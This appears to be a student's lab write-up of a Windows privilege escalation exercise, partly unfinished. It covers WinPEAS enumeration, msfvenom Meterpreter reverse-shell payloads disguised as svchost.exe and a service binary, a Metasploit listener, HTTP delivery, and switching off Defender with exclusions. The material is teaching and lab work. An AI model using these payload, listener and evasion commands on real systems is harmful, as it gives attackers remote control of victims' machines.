## Task 1: WinPEAS Enumeration
### Objective: Download, verify, and execute WinPEAS on the target system.

### Steps:

* Download the WinPEAS PowerShell script from the official GitHub repository
1. Exclude the directory so Windows Defender ignores it
<img width="1193" height="779" alt="image" src="https://github.com/user-attachments/assets/a0f074b1-3f36-4826-96f8-6b5ad5ff5bd4" />

Looks like: <img width="812" height="476" alt="image" src="https://github.com/user-attachments/assets/4b55d641-3e5a-4bd3-90a2-6ed0587dd357" />

* Open a non-elevated Powershell prompt which is your “champuser” account
* Change to the directory of the WinPeas Powershell script file.
````
cd C:\Users\champuser\winpeas
````

**Run the following command to download the WinPEAS PowerShell script directly from the official GitHub repository:**
````
Invoke-WebRequest -Uri "https://raw.githubusercontent.com/carlospolop/PEASS-ng/master/winPEAS/winPEASps1/winPEAS.ps1" -OutFile "winPEAS.ps1"
````

* Verify the file hash before execution
````
Get-FileHash winPEAS.ps1
````

Looks like:
<img width="1187" height="311" alt="image" src="https://github.com/user-attachments/assets/2c8d0b2c-1180-4e0a-a7bf-f8674dcedaca" />


* Set the PowerShell execution policy so it bypasses the Current User. Do not enable global “Unrestricted” policies. Using “Bypass” is a technique used by threat actors to run scripts quickly.
````
Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope CurrentUser -Force
````

* Perform the step above before running the script below.
* Run WinPEAS and capture the output
````
.\winPEAS.ps1 | Tee-Object -FilePath "winpeas_output_daniels.txt"
````

##### This version of the command runs the script live to take my screenshots, then pipe it to a file using Tee-Object, which allows me to see the results live while saving them.


**Funny text during test:**
<img width="1190" height="783" alt="image" src="https://github.com/user-attachments/assets/6ea793df-1188-4c3c-99b1-7b529c6251e5" />


Image of test start and color code: 
<img width="1418" height="1608" alt="image" src="https://github.com/user-attachments/assets/1489b968-4ba1-46dc-8b57-2526eebde0ad" />


Questions to Answer:
* What hash algorithm does WinPEAS use for verification? What is the file hash?
1. WinPEAS uses SHA256 for its verification
* What does the RED/YELLOW/GREEN color coding indicate?

The colors indicate: 
<img width="803" height="149" alt="image" src="https://github.com/user-attachments/assets/324b09c2-03c0-4e50-8d28-7aba801934b4" />

* How long did the full scan take? What factors affect scan duration?
1. It took about 8-10 minutes to get to this screen, then it wouldn't move for hours:
<img width="1410" height="908" alt="image" src="https://github.com/user-attachments/assets/cee3a437-aeca-4a49-82ce-e96df6b93eac" />

## Task 2: Setup Vulnerable VM
### Objective: Setup insecure settings on Windows 10 VM that allow local privilege escalation

1. Download the **winlocalpriv_escalation.zip** file from Canvas. Password for the archive is: **password**
2. Unzip the file (Compressed zipped folder):
* Locate the file in my Downloads
* Right-click the .zip file and select **Extract All...** --> **Extract**
3. Open an Elevated PowerShell Prompt
4. Navigate to regular file explorer window and open the unzipped folder
* Looks like: 
<img width="1089" height="442" alt="image" src="https://github.com/user-attachments/assets/37a28683-fcd3-4955-99b0-5072f6f65c05" />

5. Back to Powershell and type:
````
cd "C:\Users\champuser\Downloads\localpriv"
````

6. Looks like:
<img width="723" height="212" alt="image" src="https://github.com/user-attachments/assets/8e3df9bc-2f23-42f9-9fd6-609dfec0070f" />

* Document the bypass method:
<img width="1185" height="346" alt="image" src="https://github.com/user-attachments/assets/f5bfeced-f94a-481e-a535-cbc2fb94250f" />

* Document the 10 vulnerabilities to explain how it elevates privileges. This should explain what specific weakness is being exploited:

* Image 1:
<img width="1280" height="1001" alt="image" src="https://github.com/user-attachments/assets/1b1fa6d9-37e8-4368-830f-1cb65d0a8067" />


* Image 2:
<img width="767" height="539" alt="image" src="https://github.com/user-attachments/assets/67c5349e-63d6-4c42-9380-41930ac33f3f" />

## Task 4: Exploitation
### Objective: Create a payload with msfvenom, start a Metasploit listener, and Elevate ‘champuser’ to the SYSTEM context.

## On Kali
### Objective: Create malicious payloads (a malicious file - executable, web script, etc.) and listener.

### Creating a RAT
1. Open Command Prompt
2. Check IP Address
* Type:
````
ip -br addr
````
* Output:
<img width="682" height="111" alt="image" src="https://github.com/user-attachments/assets/e1a46ec1-ca20-40d8-a164-d28b819ed428" />


* **I have 2 IPs I need to see which one can reach my Windows VM**
* My Windows VM IP is **10.0.17.50**, the command is:
````
ip route get 10.0.17.50
````

* Output:
<img width="391" height="93" alt="image" src="https://github.com/user-attachments/assets/0ab560d7-66fb-4ad8-88fe-c8386d5532c1" />

3. Execute the RAT disguised as a normal executable
* Type:
````
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.17.25 LPORT=1023 -f exe > svchost.exe
````

## Malicious Windows Service
### Objective: Create a RAT disguised as a malicious service.
* Type:
````
msfvenom -p windows/meterpreter/reverse_tcp LHOST=IP LPORT=PORT -f exe-service > missing.exe
````
## Setup c2 Listener using Metasploit
### On Kali, set up a Metasploit listener.
1. Launch msfconsole
* Type:
````
msfconsole -q
````

2. Then type the commands below:
````
use exploit/multi/handler
````
##### The prompt will show: msf exploit(multi/handler) >
````
set payload windows/meterpreter/reverse_tcp
````

````
show options
````
##### (USE IT, IT'S AWESOME!! /\\/ show options is not imperative, but good command to run to know what you can configure or what the default options are for the payload)

````
set LHOST 10.0.17.25
````

````
set LPORT 1023
````

````
exploit -j
````

2. Outpout of exploit -j:
<img width="718" height="575" alt="image" src="https://github.com/user-attachments/assets/7e471954-a864-4d80-905c-7462c10f1c45" />

3. My handler is up and waiting. I can double check it's still alive anytime with the command. Should display 0:
```
jobs
````

* Output:
<img width="721" height="212" alt="image" src="https://github.com/user-attachments/assets/837f092f-cb4c-430c-8e58-148ea17a034c" />


***
***


### Download missing.exe and svchost.exe on Windows VM
1. Start on Kali VM in a new terminal
2. Elevate to root
````
sudo -i
````
3. Check for both files
````
ls
````
* Output:
<img width="708" height="239" alt="image" src="https://github.com/user-attachments/assets/7922ba84-1ee1-4540-8763-a3867e14dff6" />

4. Start a simple web server:
````
python3 -m http.server 8000
````
* Output:
<img width="715" height="341" alt="image" src="https://github.com/user-attachments/assets/8f39bb1c-954f-4f3c-a5a9-620b9de4e5d2" />

5. Switch to Windows VM
6. Go tp Chrome and type:
````
http://10.0.17.25:8000
````

7. There should be a plain directory listing page showing **missing.exe**, **svchost.exe**, and anything else in that Kali folder.
* Output:
<img width="740" height="630" alt="image" src="https://github.com/user-attachments/assets/927597d5-ea48-41b5-8648-cfa1d9cd1970" />


8. Open Windows Security via Windows Search → Virus & threat protection → Manage settings → Temporarily turn off Real-time protection

* Output:
<img width="862" height="412" alt="image" src="https://github.com/user-attachments/assets/ab83d28a-055d-44ec-bec6-3fe36355c581" />

9. Downloading missing.exe works but **svchost.exe** failed to download
10. Navigate back to an Admin PowerShell on Windows VM:
11. Do this command to:
````
Invoke-WebRequest -Uri "http://10.0.17.25:8000/svchost.exe" -OutFile "C:\Users\champuser\Downloads\svchost.exe"
````
12. Check Downloads in File Explorer
* Output:
<img width="1088" height="424" alt="image" src="https://github.com/user-attachments/assets/3593668f-421e-4895-a638-4b119f411296" />

### Triggering the callback 
1. Ensure the listener is still running on Kali
2. Redo the command:
````
jobs
````
3. On the Windows VM, navigate to the Downloads folder and run **missing.exe**

* Looks like:
<img width="1085" height="643" alt="image" src="https://github.com/user-attachments/assets/30d8b029-2f18-4f70-981f-5e425216f6f8" />

4. Add another exclusion (I did this earlier)

* Navigate to Windows Security → Virus & threat protection → Manage settings → Exclusions -> Add or remove -> File
* Looks like:
<img width="740" height="371" alt="image" src="https://github.com/user-attachments/assets/e22a0d18-3268-4ddc-80c9-96a10c59b011" />

## Troubleshooting time
### Open Task Manager → Details tab → look for **missing.exe** running as a process. If it's not there, it either got blocked/quarantined silently, or it crashed instantly.
1. 


***
***

### Vulnerability 8/10:
1. 